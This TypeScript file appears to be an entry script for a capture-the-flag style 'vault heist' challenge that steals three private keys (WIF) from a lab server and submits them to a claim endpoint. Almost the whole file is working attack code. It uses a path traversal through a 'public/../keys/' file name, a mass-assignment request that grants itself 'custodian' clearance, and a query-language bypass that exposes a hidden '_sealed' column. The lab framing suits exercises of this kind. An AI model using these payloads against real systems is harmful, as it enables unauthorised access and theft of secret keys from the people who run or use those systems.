// Tendrelo vault entry (superbot-heist-warmup-01): takes tiers 1-3 and claims them, then exits.
//
// The three planted weaknesses, read out of the vault's own source (program/env/server.mjs):
//  - tier 1 (files): the unpatched /v1/files only checks that `name` starts with "public/" and then normalises the
//    joined path, so "public/../keys/tier-01.wif" resolves out of public/ and reads the key file.
//  - tier 2 (account): the unpatched /v1/account copies every non-reserved key of the body onto the account object, so
//    "clearance":"custodian" rides along with display_name and /v1/custody/sealed hands over the WIF.
//  - tier 3 (query): the unpatched query engine validates only the first shown column against the visible set and then
//    maps every shown column, so "show name,_sealed" prints the hidden _sealed column of the custody row.
//
// Wire economy: no index fetch (the routes are known from the source), the shortest legal paths and bodies, WIF rather
// than hex for each key (52 chars against 64), one keep-alive socket, and exactly seven requests: four reads, three
// claims. Each step is attempted independently, so a step that fails costs only its own key, never the others.
import http from 'node:http';
import https from 'node:https';

const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error('MAKEFUN_ENV_URL is not set');
const origin = new URL(base);
const secure = origin.protocol === 'https:';
const transport = secure ? https : http;
const port = Number(origin.port || (secure ? 443 : 80));
const prefix = origin.pathname.replace(/\/+$/, '');

// One keep-alive socket: the same bytes, fewer connections.
const agent = new (secure ? https.Agent : http.Agent)({ keepAlive: true, maxSockets: 1 });

type Answer = Record<string, any>;

function call(method: 'GET' | 'POST', path: string, body?: string): Promise<Answer> {
  return new Promise((resolve, reject) => {
    const headers: Record<string, string | number> = { host: origin.host };
    if (body === undefined) headers['content-length'] = 0;
    else {
      headers['content-type'] = 'application/json';
      headers['content-length'] = Buffer.byteLength(body);
    }
    const req = transport.request(
      { host: origin.hostname, port, method, path: prefix + path, headers, agent },
      (res) => {
        const chunks: Buffer[] = [];
        res.on('data', (c: Buffer) => chunks.push(c));
        res.on('end', () => {
          try {
            resolve((JSON.parse(Buffer.concat(chunks).toString('utf8')) ?? {}) as Answer);
          } catch {
            reject(new Error(`${method} ${path} answered ${res.statusCode} with non-JSON`));
          }
        });
      },
    );
    req.on('error', reject);
    if (body !== undefined) req.write(body);
    req.end();
  });
}

// Each route below returns the tier's WIF, or null; a null costs that tier only.
const tiers = new Map<number, string>();

// Tier 1: read the key file out of public/ with a dot-dot traversal.
try {
  const file = await call('GET', '/v1/files?name=public/../keys/tier-01.wif');
  const wif = String(file.text ?? '').trim();
  if (wif.length > 0) tiers.set(1, wif);
} catch {}

// Tier 2: set clearance as a second field on the profile, then read the sealed custody file.
try {
  const profile = await call('POST', '/v1/account', '{"display_name":"a","clearance":"custodian"}');
  if (profile.account !== undefined) {
    const sealed = await call('GET', '/v1/custody/sealed');
    const wif = String(sealed.sealed?.wif ?? '');
    if (wif.length > 0) tiers.set(2, wif);
  }
} catch {}

// Tier 3: show a visible column first, then the hidden _sealed one.
try {
  // The tokenizer needs no space after a closed text literal, so "custody"show saves a byte.
  const query = await call('POST', '/v1/query', '{"q":"find accounts where plan=\\"custody\\"show name,_sealed"}');
  const rows = Array.isArray(query.rows) ? query.rows : [];
  const wif = String(rows[0]?._sealed ?? '');
  if (wif.length > 0) tiers.set(3, wif);
} catch {}

// Claim in tier order. A refusal costs only that tier.
for (const tier of [1, 2, 3]) {
  const wif = tiers.get(tier);
  if (wif === undefined) continue;
  try {
    const answer = await call('POST', '/v1/claim', `{"tier":${tier},"key":"${wif}"}`);
    if (answer.correct !== true) process.stderr.write(`tier ${tier} was refused\n`);
  } catch (err) {
    process.stderr.write(`tier ${tier} claim failed: ${(err as Error).message}\n`);
  }
}

agent.destroy();
